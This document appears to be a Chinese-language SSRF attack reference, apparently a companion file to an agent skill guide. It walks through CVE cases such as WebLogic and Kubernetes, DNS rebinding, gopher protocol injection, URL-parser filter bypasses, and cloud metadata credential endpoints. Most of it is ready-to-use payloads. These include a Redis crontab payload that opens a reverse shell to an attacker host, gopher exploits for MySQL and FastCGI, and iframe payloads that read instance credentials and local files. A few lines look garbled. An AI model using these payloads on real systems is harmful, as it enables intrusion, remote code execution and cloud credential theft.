# SSRF — 扩展场景与真实案例

> [SKILL.md](./SKILL.md) 的配套文档。包含额外的 CVE 案例研究、进阶绕过技术以及串链场景。
## 1. CVE 案例：WebLogic SSRF（CVE-2014-4210）

WebLogic 的 UDDI Explorer 组件通过 `operator` 参数暴露 SSRF：

```
GET /uddiexplorer/SearchPublicRegistries.jsp?operator=http://127.0.0.1:7001&rdoSearch=name&txtSearchname=test&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search
```

**利用链 — SSRF → Redis → RCE**：

```bash
# 步骤 1：通过 SSRF 对内网进行端口扫描
# 开放端口：响应很快 / 出现 "could not connect" 错误
# 关闭端口：超时 / 不同的错误

# 步骤 2：通过 SSRF 向内部 Redis（6379）发送构造好的载荷
operator=http://INTERNAL_REDIS_IP:6379/test%0D%0A%0D%0Aset%201%20%22%0A%0A%2A%2F1%20%2A%20%2A%20%2A%20%2A%20bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2FATTACKER%2F4444%200%3E%261%0A%0A%22%0D%0Aconfig%20set%20dir%20%2Fvar%2Fspool%2Fcron%2F%0D%0Aconfig%20set%20dbfilename%20root%0D%0Asave%0D%0A

# URL 解码后：通过 HTTP 请求中的 CRLF 注入发送 Redis 命令
# 写入 crontab 反弹 shell
```## 2. DNS Rebinding — 深入剖析

DNS rebinding 利用 DNS 解析与实际请求之间的时间差：

```
步骤 1：受害者服务器解析 attacker.com → 得到 1.2.3.4（合法 IP）
步骤 2：服务器校验："1.2.3.4 不是内网地址 → 允许"
步骤 3：DNS TTL 过期（或攻击者设置 TTL=0）
步骤 4：服务器发起实际请求 → 再次解析 attacker.com → 得到 169.254.169.254
步骤 5：请求打到元数据端点 → SSRF 达成
```

### 工具与服务

```text
# rbndr.us —— 自动 DNS rebinding 服务：
# 先返回 IP A，再返回 IP B
http://7f000001.a]1b3c4d5.rbndr.us/
# 交替返回 127.0.0.1 与 1.2.3.4

# singularity —— DNS rebinding 攻击框架：
# https://github.com/nccgroup/singularity

# 自建 NS：搭建权威 DNS，设置 TTL=0 并轮换 A 记录
```

### 绕过场景

| 防御措施 | DNS Rebinding 绕过方式 |
|---|---|
| 在 DNS 解析时检查 IP 黑名单 | TTL=0：解析返回安全 IP → 通过校验 → 重新解析返回内网 IP |
| 单次 DNS 查询结果被缓存 | 利用竞争条件：并行请求，一个解析到外部、一个解析到内部 |
| 应用固定 DNS 解析结果 | 并非所有 HTTP 库都会固定；一些库在重定向时重新解析 |
## 3. CVE 案例：Kubernetes SSRF（CVE-2020-8555 / CVE-2020-8562）

**CVE-2020-8555**：Kubernetes 的 kube-controller-manager 在处理卷时，若用 `glusterfs` 或 `quobyte` provisioner 创建 StorageClass，则存在 SSRF。控制器会向攻击者控制的端点发起 HTTP 请求。

**CVE-2020-8562**（修复绕过）：该修复阻断了直连内网 IP，但可通过 DNS rebinding 绕过 —— 攻击者的 DNS 在校验阶段解析到外部 IP，在实际请求阶段解析到内网 IP。
## 4. 通过 PDF/截图生成器的 SSRF

把 HTML 渲染为 PDF 或对 URL 截图的应用程序是高价值 SSRF 目标：

```html
<!-- 若 HTML 输入会被渲染成 PDF： -->
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/"></iframe>
<img src="http://internal-service:8080/admin">
<link rel="stylesheet" href="http://169.254.169.254/latest/user-data">
```

**常见工具**：wkhtmltopdf、Chrome headless、Puppeteer、PhantomJS —— 它们都会跟随重定向，且可能访问内网。
## 5. SSRF + Gopher 协议 — 完整 TCP 注入

Gopher 协议允许发送任意 TCP 数据。与 SSRF 结合后，可与任意 TCP 服务交互：

```text
# SMTP —— 发送邮件：
gopher://127.0.0.1:25/_EHLO%20attacker%0D%0AMAIL%20FROM:...

# MySQL —— 执行查询（免密码）：
gopher://127.0.0.1:3306/_[MYSQL_PACKET]

# FastCGI/PHP-FPM —— 执行 PHP：
gopher://127.0.0.1:9000/_[FASTCGI_PACKET]

# 工具：Gopherus 可为多种服务生成 gopher 载荷：
python3 gopherus.py --exploit mysql
python3 gopherus.py --exploit fastcgi
python3 gopherus.py --exploit redis
```## 6. 通过 URL 解析器差异绕过过滤

不同的 URL 解析器对"主机"的判定并不一致：

```text
# 以下写法可能绕过主机校验：
http://evil.com#@trusted.com/         # 片段与 authority 的解析歧义
http://trusted.com\@evil.com/         # 反斜杠被当作路径分隔符
http://trusted.com%00@evil.com/       # 空字节截断
http://evil.com%23@trusted.com/       # URL 编码的片段符
http://[::ffff:7f00:1]/              # IPv6 映射的 IPv4 localhost
http://0x7f.0x00.0x00.0x01/          # 十六进制表示的各段
http://0177.0.0.1/                   # 八进制表示
```## 7. 扩展的云元数据端点

### AWS ECS（容器）

```
http://169.254.170.2/v2/credentials
# 返回该 ECS 任务的临时 IAM 角色凭据
```

### GCP 详细查询

```
http://metadata.google.internal/computeMetadata/v1/?recursive=true
# 一次请求返回全部元数据（需带 Metadata-Flavor: Google 头）
http://metadata.google.internal/computeMetadata/v1beta1/
# 旧版端点 —— 可能不要求 Metadata-Flavor 头！
```

### Azure 身份令牌

```
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2021-02-01&resource=https://management.azure.com/
Headers: Metadata: true
# 返回 Azure 管理平面的 OAuth2 令牌
```

### 阿里云（Aliyun）

```
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
http://100.100.100.200/latest/meta-data/ram/security-credentials/ROLE_NAME
```

### Kubernetes

```
https://kubernetes.default.svc/api/v1/namespaces/default/secrets
# Service account token 位于：/var/run/secrets/kubernetes.io/serviceaccount/token
# CA 证书位于：/var/run/secrets/kubernetes.io/serviceaccount/ca.crt

# kubectl proxy（若已启动）：
http://127.0.0.1:8001/api/v1/namespaces/default/pods
```

### IPv6 元数据变体

```
http://[::ffff:169.254.169.254]/latest/meta-data/
http://[fd00:ec2::254]/latest/meta-data/
# 可能绕过仅针对 IPv4 的过滤规则
```## 8. 浏览器端 DNS REBINDING 与无头浏览器攻击

### DNS Rebinding（浏览器端）

```
# 与服务端 SSRF 不同 —— 这里针对的是受害者浏览器：
# 1. 受害者访问 attacker.com（DNS 解析到攻击者 IP）
# 2. JavaScript 向 attacker.com 发起请求（同源）
# 3. DNS TTL 过期，重新解析到 127.0.0.1 或内网 IP
# 4. 浏览器发出同源请求 → 命中内部服务
# 5. 攻击者的 JS 可以读取响应（同源！）

# 工具：
# - Singularity of Origin（nccgroup/singularity）
# - rbndr.us（简易 rebinding 服务）

# 防护绕过：
# - 在许多系统上 0.0.0.0 会解析到 localhost
# - 指向 localhost 的 CNAME
# - localhost CNAME 链
```

### 无头浏览器 / PDF 生成器攻击

```
# 若应用使用 headless Chrome/Puppeteer/wkhtmltopdf 渲染用户内容：

# 通过 HTML 实现 SSRF：
<iframe src="http://169.254.169.254/latest/meta-data/"></iframe>
<img src="http://169.254.169.254/latest/meta-data/">

# 本地文件读取：
<iframe src="file:///etc/passwd"></iframe>
<script>document.write(new XMLHttpRequest())</script>

# 若启用了 --no-sandbox 参数 → 具备完整浏览器利用潜力

# 远程调试端口（Chrome DevTools Protocol）：
# 若 9222 端口对外暴露：
http://127.0.0.1:9222/json → 列出调试目标
# 通过 WebSocket 连接 → 完全控制浏览器标签页
# 读取 cookie、跳转到任意 URL、执行 JS
```
